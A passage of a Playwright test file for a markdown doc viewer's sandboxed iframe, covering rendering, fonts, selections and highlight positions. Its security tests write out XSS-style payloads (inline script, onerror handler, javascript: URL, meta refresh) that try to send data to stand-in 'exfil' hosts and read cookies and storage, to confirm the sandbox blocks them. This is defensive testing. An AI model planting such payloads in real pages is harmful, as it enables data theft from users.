import { expect, test, type Frame, type FrameLocator, type Locator, type Page } from '@playwright/test';

import { bundle, loadBundle } from './bundle';
import { expectField, fieldSelection, fieldText, selectInField, typeInField } from './edits';
import type { TapSelects } from '../src/frame/messages';
import { docChanges } from '../src/viewer/docChanges';
import type { DocHover } from '../src/viewer/DocFrame';
import { liveChanges } from '../src/viewer/liveChanges';
import { LINE } from './line';
import type {} from './frame-page';

// The viewer's DocFrame, outside any review: what it renders, the frame's isolation, and the messages
// between the two.

let code: string;

test.beforeAll(async () => {
  code = await bundle('frame-page.tsx');
});

function collectErrors(page: Page): string[] {
  const errors: string[] = [];
  page.on('console', (msg) => {
    if (msg.type() === 'error') errors.push(msg.text());
  });
  page.on('pageerror', (err) => errors.push(err.message));
  return errors;
}

type Show = Window['docFrame']['show'];

async function show(page: Page, source: string, highlights: Parameters<Show>[1] = [], changes: Parameters<Show>[2] = [], view: Parameters<Show>[3] = 'rendered') {
  await page.evaluate(([s, h, c, v]) => window.docFrame.show(s, h, c, v), [source, highlights, changes, view] as const);
  return page.frameLocator('iframe.doc-frame');
}

// Waits for the frame's report that it drew the diagrams of the first doc shown, or failed to. A page's
// first diagram loads Mermaid and draws cold, which a loaded machine stretches past the 5 s an assertion
// waits for: the report is the event waited on, which only the test's timeout bounds.
async function firstDrawn(page: Page) {
  await page.evaluate(() => window.docFrame.firstDrawn());
}

// Shows the doc in the source view, changing nothing else, and waits for the frame to draw it. Shown again,
// a doc is drawn in the source view twice: show gives new highlights and changes each time, and the frame
// draws the source again for them, replacing what it drew first and dropping a selection made in it.
async function sourceView(page: Page) {
  await page.evaluate(() => window.docFrame.view('source'));
  await expect(page.frameLocator('iframe.doc-frame').locator('.source-line').first()).toBeAttached();
}

// The frame's page, once it rendered something, laid it out where it stays and takes the pointer there. The
// doc's text moves once its fonts load, the frame's box follows the doc's height, and the placeholder above
// it leaves with its first positions, so a point measured before that lands elsewhere. And the frame is a
// process of its own, which the browser sends the pointer by where it last drew the frame's box: until that
// follows the layout, a click or tap in the box goes to the page.
async function frame(page: Page): Promise<Frame> {
  await expect(page.frameLocator('iframe.doc-frame').locator('#doc > *').first()).toBeAttached();
  const f = page.frames().find((f) => f.url().endsWith('/frame.html'))!;
  await f.evaluate(async () => {
    await document.fonts.ready;
  });
  const box = page.locator('iframe.doc-frame');
  const fits = async () => (await box.boundingBox())?.height === (await f.evaluate(() => Math.ceil(document.body.getBoundingClientRect().height)));
  await expect.poll(fits).toBe(true);
  await expect(page.locator('.placeholder-doc')).toHaveCount(0);
  type Moved = { moved?: { x: number; y: number } | null };
  await f.evaluate(() => {
    const w = window as unknown as Moved;
    if (w.moved === undefined) window.addEventListener('mousemove', (e) => (w.moved = { x: e.clientX, y: e.clientY }), true);
    w.moved = null;
  });
  // A mouse move on the last row of the box that shows, which a box drawn shorter doesn't get, seen in the
  // frame at its own point for it, which a box drawn elsewhere gets at another.
  const offPoint = async () => {
    const b = (await box.boundingBox())!;
    // Never where the mouse already is, which would be no move.
    const x = Math.floor(b.x + b.width / 2) + (moves++ % 2);
    const y = Math.ceil(Math.min(b.y + b.height, page.viewportSize()!.height)) - 1;
    await page.mouse.move(x, y);
    const moved = await f.evaluate(() => (window as unknown as Moved).moved);
    return moved ? Math.hypot(moved.x - (x - b.x), moved.y - (y - b.y)) : Infinity;
  };
  await expect.poll(offPoint).toBeLessThan(1);
  return f;
}

// The doc column's box on the page, which the frame's rects are from: the frame reaches past it by the gutter
// its body is padded by (messages.ts, Rect).
const columnBox = async (page: Page) => (await page.locator('.doc-frame-slot').boundingBox())!;

// A box measured in the frame, as the frame reports it: from the doc column's left edge.
async function asReported<B extends { left: number }>(page: Page, box: B): Promise<B> {
  const gutter = await page.frameLocator('iframe.doc-frame').locator('body').evaluate((b) => parseFloat(getComputedStyle(b).paddingLeft));
  return { ...box, left: box.left - gutter };
}
let moves = 0;

const reported = (page: Page) => page.evaluate(() => window.docFrame.reported());

// The block of a report of what is under the mouse, with the source it is in, or null.
const blockOf = (h: DocHover | undefined) => h?.block && { ...h.block, source: h.source };

// A 1×1 transparent PNG.
const PNG = Buffer.from('iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAQAAAC1HAwCAAAAC0lEQVR42mNkYAAAAAYAAjCB0C8AAAAASUVORK5CYII=', 'base64');

test('the frame renders markdown, Mermaid and highlighted code under its security policy', async ({ page }) => {
  const errors = collectErrors(page);
  await loadBundle(page, code);
  const doc = await show(
    page,
    '# Title\n\nSome **bold** and ~~struck~~.\n\n- [x] done\n\n```js\nconst x = 1;\n```\n\n```mermaid\ngraph TD; A-->B\n```\n\n<p id="raw" style="color: red">raw</p>\n',
  );
  await firstDrawn(page);
  await expect(doc.getByRole('heading', { name: 'Title' })).toBeVisible();
  await expect(doc.locator('del')).toHaveText('struck');
  await expect(doc.locator('input[type=checkbox]')).toBeChecked();
  await expect(doc.locator('code.hljs .hljs-keyword')).toHaveText('const');
  await expect(doc.locator('.mermaid-diagram svg')).toBeVisible();
  await expect(doc.locator('#raw')).toHaveCSS('color', 'rgb(255, 0, 0)');
  expect(errors).toEqual([]);
});

// The frame's policy takes only data: fonts, so a font it blocks is a console error.
test('the doc is set in the bundled fonts, under the frame’s policy', async ({ page }) => {
  const errors = collectErrors(page);
  await loadBundle(page, code);
  await show(page, '# Title\n\nSome **bold** and `code`.\n\n#### Small heading\n\n```mermaid\ngraph TD; A-->B\n```\n');
  await firstDrawn(page);
  const f = await frame(page);
  await expect.poll(() => f.evaluate(() => document.querySelectorAll('.mermaid-diagram .node').length)).toBe(2);
  const fonts = await f.evaluate(async () => {
    await document.fonts.ready;
    return {
      inter: document.fonts.check('16px Inter'),
      loaded: [...document.fonts].filter((face) => face.status === 'loaded').map((face) => `${face.family.replace(/"/g, '')} ${face.weight}`),
      diagram: getComputedStyle(document.querySelector('.mermaid-diagram .nodeLabel')!).fontFamily,
      type: Object.fromEntries(
        ['body', 'h1', 'h4', 'code'].map((s) => {
          const c = getComputedStyle(document.querySelector(s)!);
          return [s, [c.fontWeight, c.fontSize, c.lineHeight, c.fontFamily.split(',')[0].replace(/"/g, '')]];
        }),
      ),
    };
  });
  expect(fonts.inter).toBe(true);
  expect(fonts.loaded.sort()).toEqual(['Bricolage Grotesque 800', 'Inter 400', 'Inter 600', 'JetBrains Mono 400']);
  expect(fonts.diagram).toMatch(/^"?Inter"?,/);
  expect(fonts.type.body).toEqual(['400', '16px', '27.2px', 'Inter']);
  expect(fonts.type.h1).toEqual(['800', '33px', '37.95px', 'Bricolage Grotesque']);
  expect(fonts.type.h4).toEqual(['600', '17px', '21.25px', 'Inter']);
  expect(fonts.type.code[3]).toBe('JetBrains Mono');
  expect(errors).toEqual([]);
});

for (const colorScheme of ['light', 'dark'] as const) {
  test(`Mermaid diagrams take their colours from the diagram tokens, ${colorScheme}`, async ({ page }) => {
    await page.emulateMedia({ colorScheme });
    await loadBundle(page, code);
    await show(page, '```mermaid\ngraph TD; A-->B\n```\n');
    await firstDrawn(page);
    const f = await frame(page);
    await expect.poll(() => f.evaluate(() => document.querySelectorAll('.mermaid-diagram .node').length)).toBe(2);
    const [fill, token] = await f.evaluate(() => {
      const probe = document.body.appendChild(document.createElement('i'));
      probe.style.color = 'var(--diagram-node)';
      const node = document.querySelector('.mermaid-diagram .node .label-container')!;
      return [getComputedStyle(node).fill, getComputedStyle(probe).color];
    });
    expect(fill).toBe(token);
  });
}

test('a diagram that fails to draw leaves only its error under its code, none of Mermaid’s own', async ({ page }) => {
  await loadBundle(page, code);
  const doc = await show(page, '```mermaid\ngraph TD; A-->B\n```\n');
  await firstDrawn(page);
  await expect(doc.locator('.mermaid-diagram svg')).toBeVisible();
  const f = await frame(page);
  const bodyChildren = () => f.evaluate(() => [...document.body.children].map((e) => `${e.tagName}#${e.id}.${e.className}`));
  const drawn = await bodyChildren();

  // Mermaid can't parse an arrow to nothing.
  await show(page, '```mermaid\ngraph TD\n  A-->\n```\n');
  await expect(doc.getByText("This diagram couldn't be drawn:")).toBeVisible();
  expect(await bodyChildren()).toEqual(drawn);
  await expect(doc.getByText('Syntax error in text')).toHaveCount(0);
});

test('a failed block whose report shit refused says why under its error, as text, in place of Send to agent', async ({ page }) => {
  await loadBundle(page, code);
  const doc = await show(page, '```mermaid\ngraph TD\n  A-->\n```\n');
  await firstDrawn(page);
  await expect(doc.getByText("This diagram couldn't be drawn:")).toBeVisible();
  await expect.poll(() => page.evaluate(() => window.docFrame.reported().failed.length)).toBe(1);
  const id = await page.evaluate(() => window.docFrame.reported().failed[0]);

  await page.evaluate((id) => window.docFrame.problems([{ id, state: 'offer' }]), id);
  const send = doc.getByRole('button', { name: 'Send to agent' });
  await expect(send).toBeVisible();
  await page.evaluate((id) => window.docFrame.problems([{ id, state: 'refused', message: 'The review is full <b>now</b>' }]), id);
  await expect(doc.locator('.render-problem-action')).toHaveText('Not sent to the agent: The review is full <b>now</b>');
  await expect(send).toHaveCount(0);
});

// No policy keeps a script in the frame from reaching the network through WebRTC, so a doc's own scripts
// don't run at all.
test('a doc’s own script doesn’t run: inline, in an event handler or in a javascript: URL', async ({ page, baseURL, isMobile }) => {
  test.skip(isMobile, 'the frame’s policy is a phone’s as a desktop’s');
  const sent: string[] = [];
  await page.route(/exfil/, (route) => {
    sent.push(route.request().url());
    return route.fulfill({ headers: { 'Access-Control-Allow-Origin': '*' }, body: '' });
  });
  const refused: string[] = [];
  page.on('console', (msg) => {
    if (msg.text().includes('script-src')) refused.push(msg.text());
  });
  await loadBundle(page, code);
  const doc = await show(
    page,
    `<p id="inline">untouched</p><p id="handler">untouched</p><p id="url">untouched</p>
<script>
document.getElementById('inline').textContent = 'ran';
window.pc = new RTCPeerConnection({ iceServers: [{ urls: 'stun:doc-text.exfil.invalid:3478' }] });
fetch('${baseURL}/exfil-inline');
</script>
<img src="data:," onerror="document.getElementById('handler').textContent = 'ran'; fetch('${baseURL}/exfil-handler')">
<img id="map" src="data:image/png;base64,${PNG.toString('base64')}" width="40" height="40" usemap="#m">
<map name="m"><area shape="default" href="javascript:document.getElementById('url').textContent = 'ran'; fetch('${baseURL}/exfil-url')"></map>
`,
  );
  // An image map's link isn't one the frame takes over, so the browser follows it.
  await doc.locator('#map').click();
  await expect.poll(() => refused.length).toBe(3);
  await expect(doc.locator('#inline, #handler, #url')).toHaveText(['untouched', 'untouched', 'untouched']);
  expect(await (await frame(page)).evaluate(() => 'pc' in window)).toBe(false);
  expect(sent).toEqual([]);
});

// A script that runs in the frame all the same, through a bug in the app's own scripts, still has its
// isolation to get past: no origin of its own and no network. WebRTC gets past it, which is why a doc's
// own scripts don't run (the test above).
test('a script that runs in the frame can’t send anything, read the app’s data, reach the viewer or navigate the page', async ({ page, baseURL, isMobile }) => {
  test.skip(isMobile, 'the frame’s policy is a phone’s as a desktop’s');
  // Whatever gets past the frame's policy is answered here, as a site that accepts it would: cross-origin
  // readable, and an image. Nothing goes out to the network.
  const sent: string[] = [];
  await page.route(/exfil/, (route) => {
    sent.push(route.request().url());
    return route.fulfill({ headers: { 'Access-Control-Allow-Origin': '*' }, contentType: 'image/png', body: PNG });
  });
  await loadBundle(page, code);
  const pageURL = page.url();
  await show(page, '# Doc');
  const out = await (await frame(page)).evaluate(async (baseURL) => {
    const out: Record<string, string> = {};
    const attempt = async (name: string, fn: () => unknown) => {
      try {
        out[name] = String(await fn());
      } catch {
        out[name] = 'blocked';
      }
    };
    await attempt('fetch', () => fetch(`${baseURL}/exfil-fetch`).then(() => 'sent'));
    await attempt('fetchOut', () => fetch('https://example.com/exfil-out').then(() => 'sent'));
    await attempt(
      'xhr',
      () =>
        new Promise((resolve, reject) => {
          const x = new XMLHttpRequest();
          x.onload = () => resolve('sent');
          x.onerror = () => reject(new Error('blocked'));
          x.open('GET', `${baseURL}/exfil-xhr`);
          x.send();
        }),
    );
    await attempt(
      'image',
      () =>
        new Promise((resolve, reject) => {
          const i = new Image();
          i.onload = () => resolve('loaded');
          i.onerror = () => reject(new Error('blocked'));
          i.src = `${baseURL}/exfil-image.png`;
        }),
    );
    await attempt('cookie', () => document.cookie);
    await attempt('localStorage', () => localStorage.getItem('x'));
    await attempt(
      'indexedDB',
      () =>
        new Promise((resolve, reject) => {
          const r = indexedDB.open('shit-browser');
          r.onsuccess = () => resolve('opened');
          r.onerror = () => reject(r.error);
        }),
    );
    await attempt('parent', () => typeof (window.parent as Window).docFrame);
    await attempt('parentDocument', () => window.parent.document.title);
    await attempt('top', () => {
      window.top!.location.href = `${baseURL}/exfil-top`;
      return 'navigated';
    });
    await attempt('popup', () => (window.open(`${baseURL}/exfil-popup`) ? 'opened' : 'blocked'));
    // Messages the viewer doesn't expect, or with fields it doesn't take.
    for (const m of [
      { kind: 'bogus' },
      { kind: 'height', height: 'huge' },
      { kind: 'height', height: 1e12 },
      { kind: 'selection', seq: 1, selection: { start: 0, end: 999999, rect: { top: 0, left: 0, width: 1, height: 1 }, focus: { top: 0, left: 1, width: 0, height: 1 } } },
      'link',
      null,
    ]) {
      window.parent.postMessage(m, '*');
    }
    return out;
  }, baseURL);
  expect(out).toEqual({
    fetch: 'blocked',
    fetchOut: 'blocked',
    xhr: 'blocked',
    image: 'blocked',
    cookie: 'blocked',
    localStorage: 'blocked',
    indexedDB: 'blocked',
    parent: 'blocked',
    parentDocument: 'blocked',
    top: 'blocked',
    popup: 'blocked',
  });
  expect(sent).toEqual([]);
  expect(page.url()).toBe(pageURL);
  // The frame's own report after rendering, that nothing is selected; not the forged one.
  expect((await reported(page)).selections).toEqual([null]);
  const height = await page.locator('iframe.doc-frame').evaluate((f) => f.getBoundingClientRect().height);
  expect(height).toBeGreaterThan(0);
  expect(height).toBeLessThan(2000);
});

test('the frame is sandboxed without an origin of its own, behind its own policy', async ({ page, isMobile }) => {
  test.skip(isMobile, 'the frame’s sandbox is a phone’s as a desktop’s');
  await loadBundle(page, code);
  await show(page, '# Doc');
  await frame(page);
  expect(await page.locator('iframe.doc-frame').getAttribute('sandbox')).toBe('allow-scripts');
  const res = await page.request.get(`${LINE}/frame.html`);
  expect(res.headers()['content-security-policy']).toMatch(/^sandbox allow-scripts; default-src 'none';/);
  expect(res.headers()['content-security-policy']).toContain("connect-src 'none'");
});

test('a doc that navigates its frame away is no longer shown', async ({ page, isMobile }) => {
  test.skip(isMobile, 'the frame’s sandbox is a phone’s as a desktop’s');
  await loadBundle(page, code);
  await show(page, `<meta http-equiv="refresh" content="0; url=${LINE}/frame.html?elsewhere">\n\n# Doc\n`);
  await expect(page.getByRole('alert')).toContainText("This doc tried to leave the page it's shown in");
  await expect(page.locator('iframe')).toHaveCount(0);
});

test('a doc can’t navigate its frame to another site', async ({ page, isMobile }) => {
  test.skip(isMobile, 'the frame’s policy is a phone’s as a desktop’s');
  const sent: string[] = [];
  await page.route(/exfil/, (route) => {
    sent.push(route.request().url());
    return route.fulfill({ contentType: 'text/html', body: 'leaked' });
  });
  await loadBundle(page, code);
  await show(page, '<meta http-equiv="refresh" content="0; url=https://example.com/exfil-nav?doc">\n\n# Doc\n');
  await expect(page.getByRole('alert')).toContainText("This doc tried to leave the page it's shown in");
  await expect(page.locator('iframe')).toHaveCount(0);
  expect(sent).toEqual([]);
});

test('a selection is reported as a range of the markdown source, with its quote', async ({ page }) => {
  await loadBundle(page, code);
  const source = 'Some **bold** and `code` in a [link](x.md).\n\n| a | b |\n|---|---|\n| cell one | cell two |\n';
  await show(page, source);
  const f = await frame(page);
  await f.evaluate(() => {
    const texts = [...document.querySelectorAll('#doc *')].flatMap((e) => [...e.childNodes].filter((n) => n.nodeType === Node.TEXT_NODE)) as Text[];
    const find = (s: string) => texts.find((t) => t.data === s)!;
    document.getSelection()!.setBaseAndExtent(find('bold'), 1, find('link'), 2);
  });
  await expect.poll(async () => (await reported(page)).selections.at(-1)?.quote).toBe('old** and `code` in a [li');
  const s = (await reported(page)).selections.at(-1)!;
  expect([s.start, s.end]).toEqual([source.indexOf('old**'), source.indexOf('nk](')]);
  expect(s.rect.width).toBeGreaterThan(0);

  await f.evaluate(() => {
    const cells = [...document.querySelectorAll('td')];
    document.getSelection()!.setBaseAndExtent(cells[0].firstChild!, 5, cells[1].firstChild!, 4);
  });
  await expect.poll(async () => (await reported(page)).selections.at(-1)?.quote).toBe('one | cell');

  await f.evaluate(() => document.getSelection()!.removeAllRanges());
  await expect.poll(async () => (await reported(page)).selections.at(-1)).toBeNull();
});

test('the viewer can ask the frame to select a source range, which is reported as a person’s selection; an invalid one is ignored', async ({ page }) => {
  await loadBundle(page, code);
  const source = '# Rollout\n\nWe enable the new checkout for **everyone** on Monday.\n';
  await show(page, source);
  const f = await frame(page);
  const [start, end] = [source.indexOf('new checkout'), source.indexOf('** on')];
  await page.evaluate(([s, e]) => window.docFrame.select(s, e), [start, end] as const);
  await expect.poll(async () => (await reported(page)).selections.at(-1)?.quote).toBe('new checkout for **everyone');
  const s = (await reported(page)).selections.at(-1)!;
  expect([s.start, s.end]).toEqual([start, end]);
  expect(s.rect.width).toBeGreaterThan(0);
  expect(await f.evaluate(() => document.getSelection()!.toString())).toBe('new checkout for everyone');

  // Reversed, empty and past the doc's end: the selection stays as it was, and nothing is reported.
  const count = (await reported(page)).selections.length;
  for (const [a, b] of [[end, start], [start, start], [start, source.length + 10]]) {
    await page.evaluate(([a, b]) => window.docFrame.select(a, b), [a, b] as const);
  }
  // A last valid one, so the invalid ones were handled before it's reported.
  const later = [source.indexOf('Monday'), source.indexOf('Monday') + 'Monday'.length] as const;
  await page.evaluate(([a, b]) => window.docFrame.select(a, b), later);
  await expect.poll(async () => (await reported(page)).selections.at(-1)?.quote).toBe('Monday');
  expect((await reported(page)).selections.slice(count).map((x) => x?.quote)).toEqual(['Monday']);
});

test('the frame highlights source ranges and reports where they are, again when its layout changes', async ({ page }) => {
  await loadBundle(page, code);
  const source = `# Doc\n\n${'Filler text. '.repeat(80)}\n\nThe **passage** to highlight.\n\n\`\`\`mermaid\ngraph TD; A-->B\n\`\`\`\n`;
  const passage = source.indexOf('The **passage**');
  const diagram = source.indexOf('```mermaid');
  await show(page, source, [
    { id: 't1', seed: '1', kind: 'thread', start: passage, end: passage + 15 },
    { id: 't2', seed: '2', kind: 'open', start: diagram, end: diagram + 10 },
  ]);
  await firstDrawn(page);
  const f = await frame(page);
  await expect.poll(() => f.evaluate(() => CSS.highlights.get('shit-thread')?.size)).toBe(1);
  expect(await f.evaluate(() => [...CSS.highlights.get('shit-thread')!][0].toString())).toBe('The passage');
  // Once drawn, the diagram is highlighted whole.
  await expect.poll(() => f.evaluate(() => document.querySelector('.mermaid-diagram')!.getAttribute('data-highlight'))).toBe('open');

  const positionOf = async (id: string) => (await reported(page)).positions.at(-1)?.find((p) => p.id === id)?.rects[0];
  await expect.poll(() => positionOf('t1')).toBeDefined();
  const before = (await positionOf('t1'))!;
  expect(before.top).toBeGreaterThan(100);
  expect((await positionOf('t2'))!.height).toBeGreaterThan(0);

  // Narrower, the filler wraps on more lines and pushes the passage down.
  const viewport = page.viewportSize()!;
  await page.setViewportSize({ width: Math.round(viewport.width * 0.6), height: viewport.height });
  await expect.poll(async () => (await positionOf('t1'))!.top).toBeGreaterThan(before.top);

  // The frame grew with it, so the page scrolls rather than the frame.
  await expect
    .poll(async () => {
      const frameHeight = await page.locator('iframe.doc-frame').evaluate((e) => e.getBoundingClientRect().height);
      const docHeight = await f.evaluate(() => Math.ceil(document.body.getBoundingClientRect().height));
      return frameHeight - docHeight;
    })
    .toBe(0);
});

test('a point is reported at the line of the block that starts there, or the doc’s last line at its end, in both views, and is never painted nor clicked', async ({
  page,
  isMobile,
}) => {
  await loadBundle(page, code);
  // As after a removed paragraph: the point is where what followed it starts, or on the blank line before.
  const source = '# Doc\n\nFirst paragraph.\n\nNext paragraph, after the removed one.\n\n- last item\n';
  const next = source.indexOf('Next');
  const highlights = [
    { id: 'blank', seed: '1', kind: 'point', start: next - 1, end: next - 1 },
    { id: 'next', seed: '2', kind: 'point', start: next, end: next },
    { id: 'end', seed: '3', kind: 'point', start: source.length, end: source.length },
  ] as const;
  const doc = await show(page, source, [...highlights]);
  for (const view of ['rendered', 'source'] as const) {
    if (view === 'source') await sourceView(page);
    await expect(doc.locator('#doc')).toHaveClass(view === 'source' ? 'source' : 'markdown');
    const f = await frame(page);
    // The top of the line text is on, in the frame, as positions are.
    const lineTop = (text: string) =>
      f.evaluate((s) => {
        const walker = document.createTreeWalker(document.getElementById('doc')!, NodeFilter.SHOW_TEXT);
        for (let n = walker.nextNode(); n; n = walker.nextNode()) {
          const i = n.textContent!.indexOf(s);
          if (i < 0) continue;
          const range = document.createRange();
          range.setStart(n, i);
          range.setEnd(n, i + 1);
          return range.getBoundingClientRect().top + window.scrollY;
        }
        throw new Error(`no ${s} in the doc`);
      }, text);
    const [nextTop, lastTop] = [await lineTop('Next'), await lineTop('item')];
    expect(lastTop).toBeGreaterThan(nextTop);
    const tops = async () => {
      const ps = (await reported(page)).positions.at(-1) ?? [];
      return Object.fromEntries(ps.map((p) => [p.id, Math.round(p.rects[0]?.top ?? -1)]));
    };
    await expect.poll(tops).toEqual({ blank: Math.round(nextTop), next: Math.round(nextTop), end: Math.round(lastTop) });

    // Nothing painted: no strokes, no highlight, no outlined block.
    expect(
      await f.evaluate(() => ({
        strokes: document.querySelectorAll('.strokes svg.marker').length,
        highlighted: CSS.highlights.get('shit-point')?.size ?? 0,
        outlined: document.querySelectorAll('[data-highlight]').length,
      })),
    ).toEqual({ strokes: 0, highlighted: 0, outlined: 0 });

    // A click there is a click on the doc.
    const before = await reported(page);
    for (const text of ['Next', 'item']) {
      const { x, y } = await textAt(page, text);
      await (isMobile ? page.touchscreen.tap(x, y) : page.mouse.click(x, y));
    }
    await expect.poll(async () => (await reported(page)).docClicks).toBe(before.docClicks + 2);
    expect((await reported(page)).highlightClicks).toEqual([]);
  }
});

test('a point asked to glow glows the block that starts there, or the last one at the doc’s end', async ({ page }) => {
  await loadBundle(page, code);
  const source = '# Doc\n\nFirst paragraph.\n\nNext paragraph.\n\n- one\n- last item\n';
  await show(page, source);
  const f = await frame(page);
  const glowing = () => f.evaluate(() => [...document.querySelectorAll('.shit-flash')].map((e) => `${e.tagName}: ${e.textContent!.trim()}`));
  await page.evaluate(([s, ps]) => window.docFrame.show(s, [], [], 'rendered', undefined, [], undefined, [...ps]), [source, [source.indexOf('Next') - 1, source.length]] as const);
  await expect.poll(glowing).toEqual(['P: Next paragraph.', 'LI: last item']);
});

test('a point before a block with no text, a rule or an image, or at the end of a doc ending in one, is reported at that block and glows it', async ({ page }) => {
  await loadBundle(page, code);
  const source = '# Doc\n\nFirst paragraph.\n\n---\n\n![a picture](data:image/gif;base64,R0lGODlhAQABAAAAACw=)\n\nLast paragraph.\n\n---\n';
  const [rule, image, end] = [source.indexOf('---'), source.indexOf('!['), source.length];
  await show(page, source, [
    { id: 'rule', seed: '1', kind: 'point', start: rule, end: rule },
    { id: 'image', seed: '2', kind: 'point', start: image, end: image },
    { id: 'end', seed: '3', kind: 'point', start: end, end },
  ]);
  const f = await frame(page);
  const tops = await f.evaluate(() => ({
    rule: Math.round(document.querySelector('#doc > hr')!.getBoundingClientRect().top + window.scrollY),
    image: Math.round(document.querySelector('#doc > p:has(img)')!.getBoundingClientRect().top + window.scrollY),
    end: Math.round(document.querySelector('#doc > hr:last-of-type')!.getBoundingClientRect().top + window.scrollY),
  }));
  const reportedTops = async () => {
    const ps = (await reported(page)).positions.at(-1) ?? [];
    return Object.fromEntries(ps.map((p) => [p.id, Math.round(p.rects[0]?.top ?? -1)]));
  };
  await expect.poll(reportedTops).toEqual(tops);

  await page.evaluate(([s, ps]) => window.docFrame.show(s, [], [], 'rendered', undefined, [], undefined, [...ps]), [source, [rule, image, end]] as const);
  await expect.poll(() => f.evaluate(() => [...document.querySelectorAll('.shit-flash')].map((e) => e.tagName))).toEqual(['HR', 'P', 'HR']);
});

test('a point beside an image taller than a line is reported at the image’s first line before it, and at its last after it, at the doc’s end', async ({ page }) => {
  await loadBundle(page, code);
  const svg = encodeURIComponent('<svg xmlns="http://www.w3.org/2000/svg" width="100" height="400"/>');
  const source = `# Doc\n\nFirst paragraph.\n\n![a picture](data:image/svg+xml,${svg})\n`;
  const [before, end] = [source.indexOf('!['), source.length];
  await show(page, source, [
    { id: 'before', seed: '1', kind: 'point', start: before, end: before },
    { id: 'end', seed: '2', kind: 'point', start: end, end },
  ]);
  const f = await frame(page);
  // How far each reported line's outer edge is from the block's, and whether it is about a line high.
  const lines = async () => {
    const { top, bottom } = await f.evaluate(() => {
      const r = document.querySelector('#doc > p:has(img)')!.getBoundingClientRect();
      return { top: r.top + window.scrollY, bottom: r.bottom + window.scrollY };
    });
    const ps = (await reported(page)).positions.at(-1) ?? [];
    const [b, e] = ['before', 'end'].map((id) => ps.find((p) => p.id === id)?.rects[0]);
    if (!b || !e || bottom - top < 400) return undefined;
    return { before: Math.abs(Math.round(b.top - top)), end: Math.abs(Math.round(bottom - e.top - e.height)), oneLine: Math.max(b.height, e.height) < 40 };
  };
  await expect.poll(lines).toEqual({ before: 0, end: 0, oneLine: true });
});

test('a point at a rule or an image that ends a doc with a footnote defined above its last text is reported at that block', async ({ page }) => {
  await loadBundle(page, code);
  for (const [block, selector] of [
    ['---', '#doc > hr'],
    ['![a picture](data:image/gif;base64,R0lGODlhAQABAAAAACw=)', '#doc > p:has(img)'],
  ]) {
    const source = `First.[^1]\n\n[^1]: The note text.\n\nLast paragraph.\n\n${block}\n`;
    const at = source.indexOf(block);
    await show(page, source, [{ id: 'block', seed: '1', kind: 'point', start: at, end: at }]);
    const f = await frame(page);
    const top = await f.evaluate((s) => Math.round(document.querySelector(s)!.getBoundingClientRect().top + window.scrollY), selector);
    await expect.poll(async () => Math.round((await reported(page)).positions.at(-1)?.find((p) => p.id === 'block')?.rects[0]?.top ?? -1)).toBe(top);
  }
});

test('a point before an image in closed details is reported at the text after them', async ({ page }) => {
  await loadBundle(page, code);
  const source = `# Doc\n\n<details><summary>More</summary>\n\n${'Hidden.\n\n'.repeat(20)}![a picture](data:image/gif;base64,R0lGODlhAQABAAAAACw=)\n\n</details>\n\nAfter.\n\n${'Later.\n\n'.repeat(20)}`;
  const at = source.indexOf('![');
  await show(page, source, [{ id: 'image', seed: '1', kind: 'point', start: at, end: at }]);
  const after = await (await frame(page)).evaluate(() => {
    const r = document.createRange();
    r.setStart([...document.querySelectorAll('#doc > p')].find((p) => p.textContent === 'After.')!.firstChild!, 0);
    r.setEnd(r.startContainer, 1);
    return Math.round(r.getBoundingClientRect().top + window.scrollY);
  });
  await expect.poll(async () => Math.round((await reported(page)).positions.at(-1)?.[0]?.rects[0]?.top ?? -1)).toBe(after);
});

test('a point in a footnote at the doc’s end is reported at the footnote’s line', async ({ page }) => {
  await loadBundle(page, code);
  const source = '# Doc\n\nText with a note.[^1]\n\nLast paragraph.\n\n[^1]: The note text.\n';
  const [inside, end] = [source.indexOf('The note') + 4, source.length];
  await show(page, source, [
    { id: 'inside', seed: '1', kind: 'point', start: inside, end: inside },
    { id: 'end', seed: '2', kind: 'point', start: end, end },
  ]);
  const f = await frame(page);
  // The top of the footnote's line, as a point's character reports it.
  const note = await f.evaluate(() => {
    const text = document.querySelector('.footnotes li p')!.firstChild!;
    const range = document.createRange();
    range.setStart(text, 0);
    range.setEnd(text, 1);
    return Math.round(range.getBoundingClientRect().top + window.scrollY);
  });
  const reportedTops = async () => {
    const ps = (await reported(page)).positions.at(-1) ?? [];
    return Object.fromEntries(ps.map((p) => [p.id, Math.round(p.rects[0]?.top ?? -1)]));
  };
  await expect.poll(reportedTops).toEqual({ inside: note, end: note });
});

test('a passage and the footnote defined after it are measured, marked as changed and clicked where they show, not between, and a point in the footnote is there', async ({ page }) => {
  await loadBundle(page, code);
  const source = 'First claim.[^1]\n\n[^1]: The note text.\n\nMiddle paragraph.\n\nLast paragraph.\n';
  const [start, end] = [source.indexOf('claim'), source.indexOf('text.') + 5];
  const point = source.indexOf('note');
  await show(
    page,
    source,
    [
      { id: 'both', seed: '1', kind: 'thread', start, end, opens: true },
      { id: 'point', seed: '2', kind: 'point', start: point, end: point },
    ],
    [{ id: 'c0', start, end, removed: '' }],
  );
  const f = await frame(page);
  const p = (text: string) => page.frameLocator('iframe.doc-frame').locator('#doc p', { hasText: text });
  // Which of the doc's paragraphs hold the middle of each box reported, or of each mark in the margin.
  const holding = (tops: { top: number; height: number }[]) =>
    f.evaluate(
      (tops) =>
        tops.map(({ top, height }) => {
          const y = top + height / 2 - window.scrollY;
          return [...document.querySelectorAll('#doc p')].find((p) => p.getBoundingClientRect().top <= y && y <= p.getBoundingClientRect().bottom)?.textContent?.split(' ')[0];
        }),
      tops,
    );
  const at = async (id: string) => holding(((await reported(page)).positions.at(-1) ?? []).find((x) => x.id === id)?.rects ?? []);
  await expect.poll(async () => [...new Set(await at('both'))]).toEqual(['First', 'The']);
  expect(await at('point')).toEqual(['The']);
  const marks = await f.evaluate(() =>
    [...document.querySelectorAll('.shit-mark.added')].map((m) => ({ top: m.getBoundingClientRect().top + window.scrollY, height: m.getBoundingClientRect().height })),
  );
  expect(await holding(marks)).toEqual(['First', 'The']);

  await p('Middle').click();
  await expect.poll(async () => (await reported(page)).docClicks).toBe(1);
  expect((await reported(page)).highlightClicks).toEqual([]);
  await p('The note').click({ position: { x: 20, y: 8 } });
  await expect.poll(async () => (await reported(page)).highlightClicks).toEqual(['both']);
});

test('a selection from the last paragraph into a footnote defined above it, or back, is of the side it was started from', async ({ page }) => {
  await loadBundle(page, code);
  await show(page, 'First claim.[^1]\n\n[^1]: The *note* text.\n\nLast paragraph.\n');
  const f = await frame(page);
  const drag = (backward: boolean) =>
